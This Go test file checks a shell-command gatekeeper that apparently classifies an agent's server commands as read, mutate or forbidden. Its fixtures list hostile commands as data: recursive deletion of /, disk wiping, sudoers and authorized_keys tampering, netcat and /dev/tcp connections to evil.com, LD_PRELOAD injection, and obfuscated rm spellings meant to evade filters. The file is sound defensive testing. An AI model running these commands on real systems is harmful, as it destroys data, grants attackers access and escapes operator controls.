// forbidden_test.go: фикстуры постоянного запретного набора и путей file_write.
package gate

import "testing"

func TestForbiddenRuleFixtures(t *testing.T) {
	cases := []struct {
		command string
		rule    string
	}{
		{"tail -f /var/log/nginx/error.log", "forbidden-tail-follow"},
		{"tail --fol /var/log/nginx/error.log", "forbidden-tail-follow"},
		{"tail --f /var/log/nginx/error.log", "forbidden-tail-follow"},
		{"journalctl -f -u nginx", "forbidden-journal-follow"},
		{"journalctl --fol -u nginx", "forbidden-journal-follow"},
		{"watch df -h", "forbidden-watch"},
		{"top", "forbidden-top"},
		{"less /var/log/syslog", "forbidden-pager"},
		{"systemctl help nginx", "forbidden-pager"},
		{"vim /etc/hosts", "forbidden-editor"},
		{"tmux attach", "forbidden-multiplexer"},
		{"crontab -e", "forbidden-crontab-edit"},
		{"systemctl stop sshd", "forbidden-stop-sshd"},
		{"systemctl disable ssh.service", "forbidden-stop-sshd"},
		{"systemctl kill sshd", "forbidden-stop-sshd"},
		{"service ssh stop", "forbidden-stop-sshd"},
		{"pkill sshd", "forbidden-stop-sshd"},
		{"killall sshd", "forbidden-stop-sshd"},
		{"rm -rf /etc", "forbidden-rm"},
		{"rm -rf /var/lib/app", "forbidden-rm"},
		{"rm -rf /var/lib/postgresql", "forbidden-rm"},
		{"rm -rf /tmp/build", "forbidden-rm"},
		{"rm -rf /var/tmp/build", "forbidden-rm"},
		{"rm --no-preserve-root -rf /", "forbidden-rm"},
		{"rm -rf ~", "forbidden-rm"},
		{"rm -rf $HOME", "forbidden-rm"},
		{"rm -rf .", "forbidden-rm"},
		{"rm -rf ..", "forbidden-rm"},
		{"rm -rf /{etc,var}", "forbidden-rm"},
		{"rm -rf /e*", "forbidden-rm"},
		{"rm -rf $DIR", "forbidden-rm"},
		{"rm -fr /", "forbidden-rm"},
		{"rm --recursive --force /var", "forbidden-rm"},
		{"rm -rf -- /", "forbidden-rm"},
		{"echo $(rm -rf /var/lib/app)", "forbidden-rm"},
		{"sudo rm -rf /", "forbidden-rm"},
		{"env rm -rf /", "forbidden-rm"},
		{"nice -n 5 rm -rf /", "forbidden-rm"},
		{"timeout 10 rm -rf /", "forbidden-rm"},
		{"command rm -rf /", "forbidden-rm"},
		{"exec rm -rf /", "forbidden-rm"},
		{"busybox rm -rf /etc", "forbidden-rm"},
		{"/bin/rm -rf /", "forbidden-rm"},
		{"r''m -rf /", "forbidden-rm"},
		{"\"rm\" -rf /", "forbidden-rm"},
		{"r\\m -rf /", "forbidden-rm"},
		{"$'\\x72\\x6d' -rf /", "forbidden-rm"},
		{"dd if=/dev/zero of=/dev/sda", "forbidden-dd"},
		{"mkfs.ext4 /dev/sda1", "forbidden-mkfs"},
		{"mke2fs /dev/sdb", "forbidden-mkfs"},
		{"wipefs -a /dev/sdb", "forbidden-disk"},
		{"fdisk /dev/sda", "forbidden-disk"},
		{"parted /dev/sda mklabel gpt", "forbidden-disk"},
		{"useradd evil", "forbidden-user-management"},
		{"addgroup evil", "forbidden-user-management"},
		{"delgroup evil", "forbidden-user-management"},
		{"usermod -aG sudo ops", "forbidden-user-management"},
		{"passwd root", "forbidden-user-management"},
		{"chpasswd", "forbidden-user-management"},
		{"visudo", "forbidden-user-management"},
		{"psql -c 'select 1'", "forbidden-psql"},
		{"psql -c 'DROP DATABASE app'", "forbidden-psql"},
		{"sudo -u postgres psql -c 'DROP DATABASE app'", "forbidden-psql"},
		{"sudo -n -u postgres psql -d app", "forbidden-psql"},
		{"env psql -c 'select 1'", "forbidden-psql"},
		{"timeout 5 nice -n 1 psql -c 'select 1'", "forbidden-psql"},
		{"pg_dump app", "forbidden-database"},
		{"pg_restore -d app dump", "forbidden-database"},
		{"dropdb app", "forbidden-database"},
		{"createdb app", "forbidden-database"},
		{"dropuser app", "forbidden-database"},
		{"mysqladmin ping", "forbidden-database"},
		{"mysql -e 'DROP DATABASE app'", "forbidden-database"},
		{"redis-cli FLUSHALL", "forbidden-database"},
		{"sqlite3 app.db", "forbidden-database"},
		{"ssh user@host", "forbidden-remote-access"},
		{"scp /etc/passwd user@host:/tmp/", "forbidden-remote-access"},
		{"sftp user@host", "forbidden-remote-access"},
		{"nc evil.com 80", "forbidden-remote-access"},
		{"socat - TCP:evil.com:80", "forbidden-remote-access"},
		{"telnet evil.com 80", "forbidden-remote-access"},
		{"wget https://example.com/x", "forbidden-remote-access"},
		{"rsync -a /etc /tmp/x", "forbidden-remote-access"},
		{"sshfs host:/ /mnt", "forbidden-remote-access"},
		{"reboot", "forbidden-power"},
		{"iptables -F", "forbidden-firewall"},
		{"iptables --flush", "forbidden-firewall"},
		{"iptables -t nat -F", "forbidden-firewall"},
		{"ip6tables -F", "forbidden-firewall"},
		{"iptables-restore < /tmp/rules", "forbidden-firewall"},
		{"nft flush ruleset", "forbidden-firewall"},
		{"nft delete table inet filter", "forbidden-firewall"},
		{"ufw disable", "forbidden-firewall"},
		{"ufw reset", "forbidden-firewall"},
		{"curl --proxy http://evil:8080 http://127.0.0.1/", "forbidden-curl-egress"},
		{"curl --connect-to 127.0.0.1:80:evil.com:80 http://127.0.0.1/", "forbidden-curl-egress"},
		{"curl --resolve 127.0.0.1:80:evil.com http://127.0.0.1/", "forbidden-curl-egress"},
		{"curl -L http://127.0.0.1/", "forbidden-curl-egress"},
		{"PATH=/tmp cat /etc/hosts", "forbidden-env-assignment"},
		{"LD_PRELOAD=/tmp/x.so cat /etc/hosts", "forbidden-env-assignment"},
		{"echo x > /etc/sudoers", "forbidden-write-sudoers"},
		{"echo x >> /etc/sudoers.d/ops", "forbidden-write-sudoers"},
		{"tee /etc/sudoers <<'EOF'\nops ALL=(ALL) NOPASSWD:ALL\nEOF", "forbidden-write-sudoers"},
		{"cp /tmp/key /root/.ssh/authorized_keys", "forbidden-write-authorized-keys"},
		{"cat /tmp/key >> ~/.ssh/authorized_keys", "forbidden-write-authorized-keys"},
		{"install -m 600 /tmp/key /home/ops/.ssh/authorized_keys", "forbidden-write-authorized-keys"},
		{"sed -i 's/a/b/' ~/.ssh/authorized_keys", "forbidden-write-authorized-keys"},
		{"echo x > /etc/shadow", "forbidden-write-shadow"},
		{"echo x > /etc/passwd", "forbidden-write-passwd"},
		{"echo x > /etc/group", "forbidden-write-group"},
		{"echo x > /etc/gshadow", "forbidden-write-gshadow"},
		{"echo x > /etc/ld.so.preload", "forbidden-write-ld-so-preload"},
		{"echo x > /etc/ssh/ssh_host_rsa_key", "forbidden-write-ssh-host-key"},
		{"touch /etc/sudoers", "forbidden-write-sudoers"},
		{"mkdir /etc/sudoers.d/x", "forbidden-write-sudoers"},
		{"patch /etc/sudoers < /tmp/p", "forbidden-write-sudoers"},
		{"patch -b /etc/sudoers < /tmp/p", "forbidden-write-sudoers"},
		{"chmod --reference /tmp/ref /etc/sudoers", "forbidden-write-sudoers"},
		{"chgrp --reference /tmp/ref /etc/shadow", "forbidden-write-shadow"},
		{"cp --t /etc/sudoers.d /tmp/x", "forbidden-write-sudoers"},
		{"install --t /etc/sudoers.d /tmp/x", "forbidden-write-sudoers"},
		{"ln --t /etc/sudoers.d /tmp/x", "forbidden-write-sudoers"},
		{"sed --i 's/a/b/' /etc/sudoers", "forbidden-write-sudoers"},
		{"chown --reference /tmp/ref /", "forbidden-permission-system"},
		{"echo x > /etc/ssh/sshd_config.d/99-x.conf", "forbidden-write-sshd-config"},
		{"mv /tmp/key /etc/ssh/sshd_config", "forbidden-write-sshd-config"},
		{"sed -i 's/a/b/' /etc/ssh/sshd_config", "forbidden-write-sshd-config"},
		{"echo x > /dev/sda", "forbidden-write-device"},
		{"cat data > /dev/nvme0n1", "forbidden-write-device"},
		{"cat data > /dev/shm/payload", "forbidden-write-device"},
		{"cat data > /dev/zero", "forbidden-write-device"},
		{"cat data > /dev/fd/1", "forbidden-write-device"},
		{"cp file $DEST", "forbidden-write-dynamic"},
		{"tee $FILE", "forbidden-write-dynamic"},
		{"echo x > /dev/tcp/1.2.3.4/80", "forbidden-network-device"},
		{"nginx -t -e /etc/sudoers", "unprovable-nginx-config"},
		{"echo x > ../../../../etc/sudoers", "forbidden-write-dynamic"},
		{"touch ../../etc/sudoers", "forbidden-write-dynamic"},
		{"cp /tmp/x ../../etc/sudoers", "forbidden-write-dynamic"},
		{"sed -i 's/a/b/' ../../etc/sudoers", "forbidden-write-dynamic"},
		{"chmod 777 ../../etc/sudoers", "forbidden-permission-system"},
		{"find /etc -fprint /etc/sudoers", "forbidden-write-sudoers"},
		{"find /etc -fprint0 /etc/shadow", "forbidden-write-shadow"},
		{"find /etc -fls /etc/sudoers", "forbidden-write-sudoers"},
		{"find /etc -fprintf /etc/sudoers DATA", "forbidden-write-sudoers"},
		{"find /etc -fprint ../../etc/sudoers", "forbidden-write-dynamic"},
		{"find /etc -fprint /dev/sda", "forbidden-write-device"},
		{"cat < /dev/tcp/1.2.3.4/80", "forbidden-network-device"},
		{"chmod -R 777 /", "forbidden-permission-system"},
		{"chown root:root /", "forbidden-permission-system"},
		{"head -n 20", "forbidden-stdin"},
		{"cat -", "forbidden-stdin"},
		{"sed -e '1e id' /etc/hosts", "forbidden-sed-exec"},
		{"sed 's/.*/echo X/e' /tmp/in", "forbidden-sed-exec"},
		{"sed -e 'w /tmp/x' /tmp/in", "forbidden-sed-write"},
		{"sed 's/a/b/w /tmp/out' /tmp/in", "forbidden-sed-write"},
		{"sed -f /tmp/script.sed /tmp/in", "forbidden-sed-script"},
		{"let x=1", "forbidden-shell-builtin"},
		{"declare -a a=1", "forbidden-shell-builtin"},
		{"printf -v a x", "forbidden-shell-builtin"},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != Forbidden || got.Rule != tc.rule {
			t.Errorf("Classify(%q) = %s (%s), want forbidden (%s)", tc.command, got.Class, got.Rule, tc.rule)
		}
	}
}

func TestHardRuleCoverage(t *testing.T) {
	covered := make(map[string]bool)
	fixtures := []string{
		"tail -f /var/log/x", "journalctl -f", "watch df", "top", "less /etc/hosts",
		"vim /etc/hosts", "tmux attach", "crontab -e", "systemctl stop sshd",
		"rm -rf /etc", "dd if=/dev/zero of=/dev/sda", "mkfs.ext4 /dev/sda1",
		"echo x > /etc/passwd", "echo x > /etc/group", "echo x > /etc/gshadow",
		"echo x > /etc/ld.so.preload", "echo x > /etc/ssh/ssh_host_rsa_key", "reboot",
		"wipefs -a /dev/sdb", "useradd evil", "psql", "pg_dump app", "ssh user@host",
		"iptables -F", "curl -L http://127.0.0.1/", "PATH=/tmp cat /etc/hosts",
		"echo x > /etc/sudoers", "cp /tmp/x /root/.ssh/authorized_keys",
		"echo x > /etc/shadow", "echo x > /etc/ssh/sshd_config",
		"echo x > /dev/sda", "cp file $DEST", "echo x > /dev/tcp/1.2.3.4/80",
		"chmod 777 /", "head -n 20",
		"eval x", "source x", "xargs rm", "parallel echo", "trap x EXIT",
		"alias x=y", "enable -f x y", "bind -x x", "su -", "sudoedit x",
		"unshare -r id", "systemd-run x", "./x.sh", "python3 -c 'x'",
		"hash -p /tmp/x ls", "find / -delete", "ip -batch /tmp/x",
		"nginx -c /tmp/x -t", "flock /tmp/x -c y", "openssl x509 -engine x",
		"bash x.sh", "bash -lc x", "bash -c \"$X\"", "$CMD",
		"awk '{print}'", "/lib64/ld-linux-x86-64.so.2 /tmp/x", "let x=1",
		"declare x=1", "printf -v a x", "sed -e '1e id' /etc/hosts",
		"sed -e 'w /tmp/x' /etc/hosts", "sed -f /tmp/x /etc/hosts",
	}
	for _, command := range fixtures {
		got := Classify(command)
		if got.Class == Forbidden {
			covered[got.Rule] = true
		}
	}
	for _, name := range policyRuleNames(defaultEngine.policy) {
		if !covered[name] {
			t.Errorf("hard rule %q has no fixture", name)
		}
	}
}

func policyRuleNames(policy *Policy) []string {
	set := make(map[string]bool)
	add := func(names ...string) {
		for _, name := range names {
			if name != "" {
				set[name] = true
			}
		}
	}
	for _, rule := range policy.Interactive.FlagTriggers {
		add(rule.Rule)
	}
	for _, rule := range policy.Interactive.Always {
		add(rule.Rule)
	}
	for _, rule := range policy.Interactive.ForbidWithoutFlags {
		add(rule.Rule)
	}
	for _, group := range policy.Commands.Named {
		add(group.Rule)
	}
	add(policy.Commands.CurlEgress.Rule)
	add(policy.SSH.Rule, policy.SSH.HelpRule)
	add(policy.Firewall.Rule)
	for _, rule := range policy.Paths.ProtectedFiles {
		add(rule.Rule)
	}
	for _, rule := range policy.Unprovable.Commands {
		add(rule)
	}
	add(
		"unprovable-script", "unprovable-interpreter", "unprovable-loader", "unprovable-hash",
		"unprovable-find", "unprovable-ip", "unprovable-nginx-config",
		"unprovable-flock", "unprovable-openssl-module", "unprovable-shell-script",
		"unprovable-shell-flags", "unprovable-shell-body", "unprovable-dynamic-command",
		"forbidden-rm", "forbidden-write-device", "forbidden-write-dynamic",
		"forbidden-network-device", "forbidden-permission-system", "forbidden-stdin",
		"forbidden-env-assignment", "forbidden-sed-exec", "forbidden-sed-write",
		"forbidden-sed-script", "forbidden-shell-builtin", "forbidden-dd",
	)
	names := make([]string, 0, len(set))
	for name := range set {
		names = append(names, name)
	}
	return names
}

func TestReadHardeningFixtures(t *testing.T) {
	cases := []struct {
		command string
		want    Class
	}{
		{"rm -rf /tmp/build", Forbidden},
		{"rm -rf /var/tmp/build", Forbidden},
		{"rm -rf ./build", Mutate},
		{"rm -rf build", Mutate},
		{"cat data > /dev/null", Read},
		{"systemctl restart sshd", Mutate},
		{"systemctl status sshd", Read},
		{"systemctl --job-mode=replace stop sshd", Forbidden},
		{"chmod 640 /etc/nginx/nginx.conf", Mutate},
		{"chmod -R 777 /var", Forbidden},
		{"chmod -R 777 ..", Forbidden},
		{"crontab -l", Read},
		{"crontab -r", Mutate},
		{"nginx -T", Read},
		{"nginx -s reload", Mutate},
		{"nginx", Mutate},
		{"nginx -t -e /etc/sudoers", Forbidden},
		{"echo x > ../../../../etc/sudoers", Forbidden},
		{"find /etc -fprint /etc/sudoers", Forbidden},
		{"find /etc -fprint /tmp/x", Mutate},
		{"dpkg -s nginx", Mutate},
		{"sed -i 's/a/b/' /etc/nginx/nginx.conf", Mutate},
		{"curl -s http://127.0.0.1:8080/health", Read},
		{"curl https://example.com/health", Forbidden},
		{"curl gopher://127.0.0.1:6379/_FLUSHALL", Forbidden},
		{"curl -s -o /tmp/x http://127.0.0.1:8080/health", Mutate},
		{"curl -s -w '%{http_code}' http://127.0.0.1:8080/health", Mutate},
		{"curl -s --write-out '%output{/tmp/x}OK' http://127.0.0.1:8080/health", Mutate},
		{"curl -sI http://127.0.0.1:8080/health", Read},
		{"/usr/sbin/nginx -t", Mutate},
		{"curl -X POST http://127.0.0.1:8080/health", Mutate},
		{"curl --trace /tmp/trace http://127.0.0.1:8080/health", Mutate},
		{"curl -s --data-ascii=x http://127.0.0.1:8080/health", Mutate},
		{"curl -s --libcurl=/tmp/x.c http://127.0.0.1:8080/health", Mutate},
		{"curl -s --hsts=/tmp/x http://127.0.0.1:8080/health", Mutate},
		{"curl -s --etag-save=/tmp/x http://127.0.0.1:8080/health", Mutate},
		{"curl -s --alt-svc=/tmp/x http://127.0.0.1:8080/health", Mutate},
		{"curl -s --unknown-long http://127.0.0.1:8080/health", Mutate},
		{"curl -s --url http://127.0.0.1:8080/health", Read},
		{"openssl x509 -in /etc/ssl/certs/ca-certificates.crt -noout -text", Read},
		{"openssl x509 -in cert.pem -out /tmp/x", Mutate},
		{"openssl s_client -connect 127.0.0.1:443", Read},
		{"openssl s_client -connect evil.com:443", Forbidden},
		{"openssl x509 -req -CAcreateserial -in cert.csr", Mutate},
		{"openssl s_client -quiet -connect 127.0.0.1:443", Mutate},
		{"systemd-analyze verify nginx.service", Read},
		{"systemd-analyze set-log-level emerg", Mutate},
		{"journalctl -u nginx -n 100", Read},
		{"journalctl --cursor-file=/tmp/c -u nginx", Mutate},
		{"journalctl --vacuum-size=100M", Mutate},
		{"journalctl --rotate", Mutate},
		{"journalctl --smart-relinquish-var", Mutate},
		{"ss -lntp", Read},
		{"ss -K dst 1.2.3.4", Mutate},
		{"ip a", Read},
		{"ip link set eth0 up", Mutate},
		{"ip link s eth0 down", Mutate},
		{"ip a a 1.2.3.4/32 dev eth0", Mutate},
		{"ip addr d 1.2.3.4/32 dev eth0", Mutate},
		{"ip addr f dev eth0", Mutate},
		{"ip route a 10.0.0.0/8 via 1.2.3.4", Mutate},
		{"ip route f", Mutate},
		{"ip neigh d 1.2.3.4 dev eth0", Mutate},
		{"sudo ip link s eth0 down", Mutate},
		{"find /etc/nginx -name '*.conf'", Read},
		{"find /etc -fprint /tmp/x", Mutate},
		{"find /etc -fprintf /tmp/x DATA", Mutate},
		{"find /etc -delete", Forbidden},
		{"hostnamectl", Read},
		{"hostnamectl status", Read},
		{"wc --files0-from=/dev/stdin /etc/hosts", Forbidden},
		{"du --files0-from=-", Forbidden},
		{"file -", Forbidden},
		{"cat /dev/fd/0", Forbidden},
		{"cat /proc/self/fd/0", Forbidden},
	}
	for _, tc := range cases {
		got := Classify(tc.command)
		if got.Class != tc.want {
			t.Errorf("Classify(%q) = %s (%s), want %s", tc.command, got.Class, got.Rule, tc.want)
		}
	}
}

func TestFileWritePaths(t *testing.T) {
	cases := []struct {
		path string
		want Result
	}{
		{"/etc/sudoers", Result{Class: Forbidden, Rule: "forbidden-write-sudoers", Cause: "/etc/sudoers"}},
		{"/etc/sudoers.d/x", Result{Class: Forbidden, Rule: "forbidden-write-sudoers", Cause: "/etc/sudoers.d/x"}},
		{"/root/.ssh/authorized_keys", Result{Class: Forbidden, Rule: "forbidden-write-authorized-keys", Cause: "/root/.ssh/authorized_keys"}},
		{"/home/ops/.ssh/authorized_keys", Result{Class: Forbidden, Rule: "forbidden-write-authorized-keys", Cause: "/home/ops/.ssh/authorized_keys"}},
		{"/etc/shadow", Result{Class: Forbidden, Rule: "forbidden-write-shadow", Cause: "/etc/shadow"}},
		{"/etc/ssh/sshd_config", Result{Class: Forbidden, Rule: "forbidden-write-sshd-config", Cause: "/etc/ssh/sshd_config"}},
		{"/etc/ssh/sshd_config.d/99.conf", Result{Class: Forbidden, Rule: "forbidden-write-sshd-config", Cause: "/etc/ssh/sshd_config.d/99.conf"}},
		{"/dev/sda", Result{Class: Forbidden, Rule: "forbidden-write-device", Cause: "/dev/sda"}},
		{"/dev/null", Result{Class: Forbidden, Rule: "forbidden-write-device", Cause: "/dev/null"}},
		{"/dev/shm/x", Result{Class: Forbidden, Rule: "forbidden-write-device", Cause: "/dev/shm/x"}},
		{"/dev/tcp/1.2.3.4/80", Result{Class: Forbidden, Rule: "forbidden-network-device", Cause: "/dev/tcp/1.2.3.4/80"}},
		{"/etc/passwd", Result{Class: Forbidden, Rule: "forbidden-write-passwd", Cause: "/etc/passwd"}},
		{"/etc/group", Result{Class: Forbidden, Rule: "forbidden-write-group", Cause: "/etc/group"}},
		{"/etc/gshadow", Result{Class: Forbidden, Rule: "forbidden-write-gshadow", Cause: "/etc/gshadow"}},
		{"/etc/ld.so.preload", Result{Class: Forbidden, Rule: "forbidden-write-ld-so-preload", Cause: "/etc/ld.so.preload"}},
		{"/etc/ssh/ssh_host_rsa_key", Result{Class: Forbidden, Rule: "forbidden-write-ssh-host-key", Cause: "/etc/ssh/ssh_host_rsa_key"}},
		{"relative/file", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "relative/file"}},
		{"~/.ssh/authorized_keys", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "~/.ssh/authorized_keys"}},
		{"/etc/nginx/../sudoers", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "/etc/nginx/../sudoers"}},
		{"/tmp/a*", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "/tmp/a*"}},
		{"/tmp/{a,b}", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "/tmp/{a,b}"}},
		{"/tmp/a\x00b", Result{Class: Forbidden, Rule: "invalid-write-path", Cause: "/tmp/a\x00b"}},
		{"/etc/nginx/nginx.conf", Result{Class: Mutate, Rule: "file-write", Cause: "/etc/nginx/nginx.conf"}},
		{"/tmp/backup.txt", Result{Class: Mutate, Rule: "file-write", Cause: "/tmp/backup.txt"}},
	}
	for _, tc := range cases {
		got := ClassifyFileWritePath(tc.path)
		if got != tc.want {
			t.Errorf("ClassifyFileWritePath(%q) = %+v, want %+v", tc.path, got, tc.want)
		}
	}
}

func TestCheckCopyLike(t *testing.T) {
	engine := &Engine{policy: defaultPolicy}
	dyn := func(value string) arg {
		return arg{value: value, raw: value, static: false}
	}
	baseSpec := CopyLikePolicy{
		Command:            "cp",
		CheckAll:           false,
		TargetDirFlags:     []string{"-t", "--target-directory"},
		ValueFlags:         []string{"-S", "--suffix"},
		OptionalValueFlags: []string{"--backup"},
		BoolFlags:          []string{"-v"},
		DirectoryFlags:     []string{"-d", "--directory"},
	}
	allSpec := baseSpec
	allSpec.Command = "mv"
	allSpec.CheckAll = true
	cases := []struct {
		name    string
		spec    CopyLikePolicy
		args    []arg
		want    Result
		wantBad bool
	}{
		{
			name: "empty args",
			spec: baseSpec,
			args: nil,
		},
		{
			name: "last allowed operand",
			spec: baseSpec,
			args: staticArgs("/tmp/a", "/tmp/b"),
		},
		{
			name: "non-last operand not checked without check_all",
			spec: baseSpec,
			args: staticArgs("/etc/sudoers", "/tmp/b"),
		},
		{
			name:    "last forbidden operand",
			spec:    baseSpec,
			args:    staticArgs("/tmp/a", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "bool flags skipped",
			spec: baseSpec,
			args: staticArgs("-v", "/etc/sudoers", "/tmp/a"),
		},
		{
			name: "unknown dash arg skipped",
			spec: baseSpec,
			args: staticArgs("--unknown", "/etc/sudoers", "/tmp/a"),
		},
		{
			name: "optional flag does not eat next",
			spec: baseSpec,
			args: staticArgs("--backup", "/etc/sudoers", "/tmp/a"),
		},
		{
			name: "value flag eats next",
			spec: baseSpec,
			args: staticArgs("-S", "/etc/sudoers", "/tmp/a"),
		},
		{
			name: "long value flag eats next",
			spec: baseSpec,
			args: staticArgs("--suffix", "/etc/sudoers", "/tmp/a"),
		},
		{
			name: "long value prefix eats next",
			spec: baseSpec,
			args: staticArgs("--suf", "/etc/sudoers", "/tmp/a"),
		},
		{
			name:    "long value equals does not eat next",
			spec:    baseSpec,
			args:    staticArgs("--suffix=/etc/sudoers", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "value flag at end does not eat",
			spec: baseSpec,
			args: staticArgs("/tmp/a", "-S"),
		},
		{
			name:    "double dash stops options",
			spec:    baseSpec,
			args:    staticArgs("--", "-t", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "single dash is operand",
			spec: baseSpec,
			args: staticArgs("/etc/sudoers", "-"),
		},
		{
			name:    "target dir short checked",
			spec:    baseSpec,
			args:    staticArgs("-t", "/etc/sudoers", "/tmp/a"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name:    "target dir long equals checked",
			spec:    baseSpec,
			args:    staticArgs("--target-directory=/etc/sudoers", "/tmp/a"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name:    "target dir long prefix checked",
			spec:    baseSpec,
			args:    staticArgs("--target-dir", "/etc/sudoers", "/tmp/a"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "target dir skips operands without check_all",
			spec: baseSpec,
			args: staticArgs("-t", "/tmp/dir", "/etc/sudoers"),
		},
		{
			name: "target dir missing next",
			spec: baseSpec,
			args: staticArgs("-t"),
		},
		{
			name: "target dir long missing next",
			spec: baseSpec,
			args: staticArgs("--target-directory"),
		},
		{
			name: "target dir missing next with directory flag",
			spec: baseSpec,
			args: staticArgs("-d", "-t"),
		},
		{
			name:    "directory flag enables check_all",
			spec:    baseSpec,
			args:    staticArgs("-d", "/etc/sudoers", "/tmp/a"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name:    "long directory flag enables check_all",
			spec:    baseSpec,
			args:    staticArgs("--directory", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "directory flag after double dash not parsed",
			spec: baseSpec,
			args: staticArgs("--", "-d", "/etc/sudoers", "/tmp/a"),
		},
		{
			name:    "target dir and directory flag check positionals",
			spec:    baseSpec,
			args:    staticArgs("-d", "-t", "/tmp/dir", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name:    "target dir error returned before positional",
			spec:    baseSpec,
			args:    staticArgs("-d", "-t", "/etc/sudoers", "/etc/passwd"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "target dir and check_all with allowed target",
			spec: baseSpec,
			args: staticArgs("-d", "-t", "/tmp/dir", "/tmp/a"),
		},
		{
			name:    "check_all spec checks first operand",
			spec:    allSpec,
			args:    staticArgs("/etc/sudoers", "/tmp/a"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name:    "check_all spec checks last operand",
			spec:    allSpec,
			args:    staticArgs("/tmp/a", "/etc/sudoers"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-sudoers"},
			wantBad: true,
		},
		{
			name: "dynamic last operand",
			spec: baseSpec,
			args: []arg{
				{value: "/tmp/a", raw: "/tmp/a", static: true},
				dyn("$DST"),
			},
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name: "dynamic first operand ignored without check_all",
			spec: baseSpec,
			args: []arg{dyn("$SRC"), {value: "/tmp/a", raw: "/tmp/a", static: true}},
		},
		{
			name:    "dynamic first operand checked with check_all",
			spec:    allSpec,
			args:    []arg{dyn("$SRC"), {value: "/tmp/a", raw: "/tmp/a", static: true}},
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name: "dynamic token starting dash is not parsed as flag",
			spec: baseSpec,
			args: []arg{dyn("-t"), dyn("/tmp/dir"), {value: "/tmp/a", raw: "/tmp/a", static: true}},
		},
		{
			name:    "dynamic target dir value",
			spec:    baseSpec,
			args:    []arg{{value: "-t", raw: "-t", static: true}, dyn("$DIR"), {value: "/etc/sudoers", raw: "/etc/sudoers", static: true}},
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name:    "empty operand is dynamic",
			spec:    baseSpec,
			args:    staticArgs(""),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name:    "glob operand is dynamic",
			spec:    baseSpec,
			args:    staticArgs("/tmp/a", "/tmp/*"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name:    "dotdot operand is dynamic",
			spec:    baseSpec,
			args:    staticArgs("/tmp/../etc/x"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-dynamic"},
			wantBad: true,
		},
		{
			name:    "device operand forbidden",
			spec:    baseSpec,
			args:    staticArgs("/dev/sda"),
			want:    Result{Class: Forbidden, Rule: "forbidden-write-device"},
			wantBad: true,
		},
		{
			name:    "network device operand forbidden",
			spec:    baseSpec,
			args:    staticArgs("/dev/tcp/1.2.3.4/80"),
			want:    Result{Class: Forbidden, Rule: "forbidden-network-device"},
			wantBad: true,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, bad := engine.checkCopyLike(tc.spec, tc.args)
			if bad != tc.wantBad || got != tc.want {
				t.Fatalf("checkCopyLike(%+v, %+v) = %+v, %v; want %+v, %v", tc.spec, tc.args, got, bad, tc.want, tc.wantBad)
			}
		})
	}
}

func TestCheckCopyLikeDefaultPolicySpecs(t *testing.T) {
	engine := &Engine{policy: defaultPolicy}
	find := func(command string) CopyLikePolicy {
		for _, spec := range defaultPolicy.Writes.CopyLike {
			if spec.Command == command {
				return spec
			}
		}
		t.Fatalf("copy_like spec for %q not found", command)
		return CopyLikePolicy{}
	}
	cases := []struct {
		command string
		args    []string
		want    Result
		wantBad bool
	}{
		{"cp", []string{"/etc/sudoers", "/tmp/b"}, Result{}, false},
		{"cp", []string{"/tmp/a", "/etc/sudoers"}, Result{Class: Forbidden, Rule: "forbidden-write-sudoers"}, true},
		{"cp", []string{"-t", "/etc/sudoers", "/tmp/a"}, Result{Class: Forbidden, Rule: "forbidden-write-sudoers"}, true},
		{"cp", []string{"-S", "/etc/sudoers", "/tmp/a"}, Result{}, false},
		{"mv", []string{"/etc/sudoers", "/tmp/b"}, Result{Class: Forbidden, Rule: "forbidden-write-sudoers"}, true},
		{"install", []string{"-d", "/etc/sudoers"}, Result{Class: Forbidden, Rule: "forbidden-write-sudoers"}, true},
		{"install", []string{"-m", "755", "/tmp/a", "/tmp/b"}, Result{}, false},
	}
	for _, tc := range cases {
		got, bad := engine.checkCopyLike(find(tc.command), staticArgs(tc.args...))
		if bad != tc.wantBad || got != tc.want {
			t.Errorf("checkCopyLike(%s %v) = %+v, %v; want %+v, %v", tc.command, tc.args, got, bad, tc.want, tc.wantBad)
		}
	}
}
